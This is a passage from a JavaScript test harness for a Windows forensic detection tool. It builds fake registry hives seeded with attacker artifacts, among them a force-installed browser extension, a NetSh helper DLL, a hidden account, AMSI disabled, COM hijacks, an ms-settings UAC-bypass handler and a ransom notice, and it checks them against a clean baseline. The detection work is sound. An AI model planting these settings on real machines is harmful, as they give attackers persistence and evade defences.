    "Microsoft\\Windows\\CurrentVersion\\Policies\\Google": { values: {} }, "Policies\\Google\\Chrome\\ExtensionInstallForcelist": { t: at(3), values: { 1: "aaaabbbbccccddddeeeeffffgggghhhh;https://updates.example.net/x.xml", 2: "bbbbbbbbccccddddeeeeffffgggghhhh;https://clients2.google.com/service/update2/crx" } },
    "Microsoft\\NetSh": { t: at(8), values: { 2: "ifmon.dll", 4: "newhelper.dll", a: "C:\\ProgramData\\netsh.dll" } },
    "Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\SpecialAccounts\\UserList": { t: at(8), values: { support: 0, "b.example": 1 } },
    "Microsoft\\Windows\\CurrentVersion\\Policies\\System": { t: at(8), values: { EnableLUA: 1, LocalAccountTokenFilterPolicy: 1, legalnoticecaption: "Read this", legalnoticetext: "All of your files have been encrypted." } }, "Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging": { values: { EnableScriptBlockLogging: 1 } } }],
  "C/Users/j.example/NTUSER.DAT": ["NTUSER.DAT", { [U + "Microsoft\\Windows\\CurrentVersion\\Explorer"]: { values: {} }, Environment: { t: at(8), values: { TEMP: "%USERPROFILE%\\AppData\\Local\\Temp", UserInitMprLogonScript: "C:\\ProgramData\\logon.bat" } }, "Control Panel\\Desktop": { values: { "SCRNSAVE.EXE": "C:\\Windows\\system32\\scrnsave.scr" } }, [U + "Microsoft\\Windows Script\\Settings"]: { t: at(8), values: { AmsiEnable: 0 } },
    [U + "Sysinternals\\PsExec"]: { t: at(4), values: { EulaAccepted: 1 } }, [U + "Sysinternals\\ZoomIt"]: { t: at(4), values: { EulaAccepted: 1 } }, [U + "Sysinternals\\ProcDump"]: { t: at(4), values: { EulaAccepted: 0 } },
    [U + "Microsoft\\Windows\\CurrentVersion\\Lxss\\{a0000001-0000-4000-8000-000000000001}"]: { t: at(5), values: { DistributionName: "Ubuntu", BasePath: "\\\\?\\C:\\Users\\j.example\\AppData\\Local\\wsl\\{a0000001}" } },
    [U + "Microsoft\\Office\\16.0\\Word\\Security\\Trusted Documents\\TrustRecords"]: { t: at(6), values: { "file:///C:/Users/j.example/Downloads/invoice.docm": trust([255, 255, 255, 127]), "%USERPROFILE%/Documents/notes.docx": trust([1, 0, 0, 0]) } } }],
  "C/Users/j.example/AppData/Local/Microsoft/Windows/UsrClass.dat": ["UsrClass.dat", { "Local Settings\\Software": { values: {} },
    "CLSID\\{a0000001-0000-4000-8000-000000000002}\\InprocServer32": { t: at(7), values: { "": "C:\\Users\\j.example\\AppData\\Roaming\\a.dll" } }, "CLSID\\{a0000001-0000-4000-8000-000000000003}\\InprocServer32": { t: at(7), values: { "": "C:\\Windows\\System32\\shell32.dll" } },
    // One trusted part of Windows sent to a script; an account's own choice for what Windows has itself; and another file manager.
    "ms-settings\\shell\\open\\command": { t: at(9), values: { "": "%TEMP%\\r.bat", DelegateExecute: "" } }, "exefile\\shell\\open\\command": { t: at(9), values: { "": '"%1" %*' } },
    "Folder\\shell\\open\\command": { t: at(9), values: { "": '"C:\\Program Files\\Example Files\\files.exe" "%1"' } }, "ms-settings-example\\shell\\open\\command": { t: at(9), values: { "": "C:\\Example\\a.exe" } } }],
};
// What an ordinary Windows has in the same places. It must give nothing, whatever the values are called.
const stock = {
  SYSTEM: { Select: { values: { Current: 1 } }, [S + "Services\\Tcpip"]: { values: {} }, [S + "Control\\MiniNtx"]: { values: {} },
    [S + "Control\\Lsa"]: { values: { "Security Packages": ['""'], "Notification Packages": ["rassfm", "scecli"], "Authentication Packages": ["msv1_0"], LimitBlankPasswordUse: 1, EveryoneIncludesAnonymous: 0 } }, [S + "Control\\SafeBoot\\Network\\Dhcp"]: { values: { "": "Service" } }, [S + "Control\\SafeBoot\\Minimal\\MsMpSvc"]: { values: { "": "Service" } }, [S + "Services\\LanmanServer\\Parameters"]: { values: { NullSessionShares: ["COMCFG", "DFS$"] } }, [S + "Control\\Lsa\\OSConfig"]: { values: { "Security Packages": ["kerberos", "msv1_0", "schannel", "wdigest", "tspkg", "pku2u", "cloudap"] } },
    [S + "Control\\SecurityProviders\\WDigest"]: { values: { UseLogonCredential: 0 } }, [S + "Control\\Session Manager"]: { values: { BootExecute: ["autocheck autochk /q /v *"] } },
    ...Object.fromEntries(Object.entries({ Appmon: "AppMon.dll", "Local Port": "localspl.dll", "Microsoft Shared Fax Monitor": "FXSMON.DLL", "Standard TCP/IP Port": "tcpmon.dll", "USB Monitor": "usbmon.dll", "WSD Port": "APMon.dll" }).map(([name, Driver]) => [S + "Control\\Print\\Monitors\\" + name, { values: { Driver } }])),
    [S + "Services\\W32Time\\TimeProviders\\NtpServer"]: { values: { DllName: "%systemroot%\\system32\\w32time.dll" } }, [S + "Services\\W32Time\\TimeProviders\\VMICTimeProvider"]: { values: { DllName: "%SystemRoot%\\System32\\vmictimeprovider.dll" } },
    [S + "Control\\Terminal Server"]: { values: { fDenyTSConnections: 1 } }, [S + "Control\\Terminal Server\\WinStations\\RDP-Tcp"]: { values: { UserAuthentication: 0 } } },
  SOFTWARE: { "Microsoft\\Windows NT\\CurrentVersion": { values: { ProductName: "Windows 11 Pro" } }, "Microsoft\\Windows\\CurrentVersion\\Run": { values: {} }, "Microsoft\\Windows NT\\CurrentVersion\\Windows": { values: { AppInit_DLLs: "", LoadAppInit_DLLs: 0 } },
    ...Object.fromEntries(["U", "/UserInstall", "%SystemRoot%\\system32\\unregmp2.exe /FirstLogon", "C:\\Windows\\System32\\ie4uinit.exe -UserConfig", '"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\1.2.3\\Installer\\setup.exe" --configure-user-settings --verbose-logging --system-level --msedge'].map((StubPath, i) => ["Microsoft\\Active Setup\\Installed Components\\{b000000" + i + "}", { values: { StubPath } }])),
    "Microsoft\\NetSh": { values: { 2: "ifmon.dll", 4: "rasmontr.dll" } }, "Microsoft\\Windows\\CurrentVersion\\Policies\\System": { values: { EnableLUA: 1, ConsentPromptBehaviorAdmin: 5, legalnoticecaption: "Authorised use only", legalnoticetext: "This network is monitored. The data on this computer is encrypted. Do not try to decrypt or copy files you were not given." } } },
};
const quiet = Object.entries(stock).flatMap(([name, keys]) => (TRAWL_READ.registry.read(reg.hive({ keys }), { name, path: "C/Windows/System32/config/" + name }).events || []).map((e) => [e.kind, e.detail]));
if (!Object.entries(stock).every(([name, keys]) => TRAWL_READ.registry.read(reg.hive({ keys }), { name, path: "C/Windows/System32/config/" + name }).records)) throw new Error("the ordinary hives were not read");
const registry = [];
for (const [where, [name, keys]] of Object.entries(hives)) {
  const bytes = reg.hive({ keys });
  files.push([where, bytes]);
  for (const e of TRAWL_READ.registry.read(bytes, { name, path: where, user: where.includes("Users") ? "j.example" : "" }).events) registry.push([e.kind, e.what, e.path || "", e.detail || "", e.host || ""]);
}

global.postMessage = (d) => {
  const stop = (say) => { console.error(say); process.exit(1); };
  if (d.type === "error") stop(d.message);
  if (d.type === "done") return global.onmessage({ data: { type: "findings", id: 1 } });
  if (!d.id) return;
  if (d.error) stop(d.error);
  const found = d.result.findings.filter((f) => !f.event || !COMMANDS.some(([, , line]) => line === f.event.command)).map((f) => [f.rule, f.name || "", f.calm || "", f.count || 1]);
  const base = d.result.findings.filter((f) => /^ev-(?:sql-|logon-failed)/.test(f.rule)).map((f) => [f.rule, f.event.n, f.event.src]);
  const told = d.result.findings.filter((f) => f.rule === "ev-server-command").map((f) => [f.event.what, f.names.length ? f.names.map((n) => n.split("  ").slice(2).join("  ")) : [f.event.command]]);
  const served = { told, want: SERVED.filter(([yes]) => yes).map(([, , , line]) => line), not: SERVED.filter(([yes]) => !yes).map(([, , , line]) => line) };
  const commands = COMMANDS.map(([want, , line]) => [want, line, d.result.findings.filter((f) => f.event && f.event.command === line).map((f) => f.rule)]);
  process.stdout.write(JSON.stringify({ says, registry, quiet, found, commands, served, base }), () => process.exit(0));
};
window.JEB_WORKER();
global.onmessage({ data: { type: "load", rules: window.JEB_RULES, includeDeleted: false, files: files.map(([p, b]) => ({ path: p, file: new File([b], p.split("/").pop()) })) } });
